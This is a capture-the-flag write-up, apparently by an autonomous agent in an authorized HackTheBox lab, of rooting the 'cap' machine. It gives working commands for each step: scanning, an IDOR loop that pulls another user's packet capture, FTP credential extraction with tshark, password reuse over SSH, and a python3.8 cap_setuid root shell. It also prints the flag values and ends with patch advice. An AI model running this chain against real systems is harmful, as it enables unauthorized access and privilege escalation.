<!--
Source: solved live by ARTEX (autonomous agent) 2026-12-24, authorized HackTheBox
lab machine. Evidence: reports/htb-10.129.8.141-2026-12-24/ (full REPORT.md with
verbatim PoCs, findings 2/3/4).
Machine: HTB "Security Dashboard" box, 10.129.8.141 (hostname `cap`), easy Linux.
-->
# 10.129.8.141 (`cap`) — HTB easy Linux, solved 2026-12-24

## Chain

1. Full TCP connect scan → 3 ports: **21/ftp, 22/ssh, 80/http**.
2. Port 80 = "Security Dashboard" (Flask/gunicorn). `/capture` assigns the
   anonymous client its own snapshot id (`Location: /data/1`).
3. **IDOR**: `GET /data/0` returns **another user's (admin's) snapshot** while
   ids 2–10 redirect (302) — the authz check exists but permits id 0.
4. `GET /download/0` → **admin's 9935-byte PCAP** containing a cleartext FTP
   session: `USER nathan / PASS …`.
5. Credentials validate on FTP (anonymous refused 530) → **user.txt**.
6. Same password works on **SSH** (password auth) → shell as `nathan`.
7. `getcap -r /` → `/usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip`
   → `os.setuid(0)` → **root** → **root.txt**.

## Steps

### 1. Recon

```bash
nmap -sT -Pn -n -T4 --open -p 1-1024 10.129.8.141        # 21, 22, 80
nmap -sT -Pn -n -T4 --open -p 1025-65535 10.129.8.141    # nothing else open
curl -sS -i http://10.129.8.141/                          # Flask behind gunicorn
```

### 2. IDOR on the packet-capture snapshots

```bash
curl -sS -i http://10.129.8.141/capture        # 302 -> Location: /data/1
for i in 0 1 2 3 4 5 6 7 8 9 10; do
  curl -sS -o /dev/null -w "data/$i -> %{http_code} %{size_download}\n" http://10.129.8.141/data/$i
done
# data/0 -> 200 (17147 B, different snapshot!), data/2..10 -> 302
curl -sS -o pcap_0 http://10.129.8.141/download/0    # 200, 9935 B, application/vnd.tcpdump.pcap
```

### 3. FTP credentials out of the PCAP

```bash
tshark -r pcap_0 -Y ftp -T fields -e ftp.request.command -e ftp.request.arg
# USER nathan / PASS <redacted> / RETR notes.txt
curl -sS "ftp://10.129.8.141/" --user "nathan:<redacted>"                  # 226, lists user.txt
curl -sS "ftp://10.129.8.141/user.txt" --user "nathan:<redacted>" -o user.txt
cat user.txt    # c316a75ace65bb31d7967cc5385c3816   === user flag
```

### 4. SSH with the reused password

```bash
sshpass -p '<redacted>' ssh -o PubkeyAuthentication=no \
  -o PreferredAuthentications=password nathan@10.129.8.141 \
  'id; hostname; cat /home/nathan/user.txt'
# uid=1001(nathan) ... hostname: cap ; user.txt: c316a75ace65bb31d7967cc5385c3816
# sudo -l -> "Sorry, user nathan may not run sudo on cap." ; no crontab
```

### 5. Root via file capability on the interpreter

```bash
getcap -r / 2>/dev/null
# /usr/bin/python3.8 = cap_setuid,cap_net_bind_service+eip   <- sole cap_setuid carrier
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/sh")'
# uid=0(root) gid=1001(nathan)
cat /root/root.txt    # 3aa528052739d2a79539791b1528c9eb   === root flag
```

## Privesc insight

A general-purpose interpreter must never carry `cap_setuid` in its **effective**
set: the capability applies to every caller, so any local code execution =
instant root. GTFOBins `cap_setuid` technique; no sudo/cron/kernel bug needed.

## Patch pointers

See `reports/htb-10.129.8.141-2026-12-24/vulnerabilities.md`: require auth +
ownership checks on `/data/<id>`/`/download/<id>`, disable SSH password auth,
rotate the exposed credential, drop `cap_setuid` from interpreters.
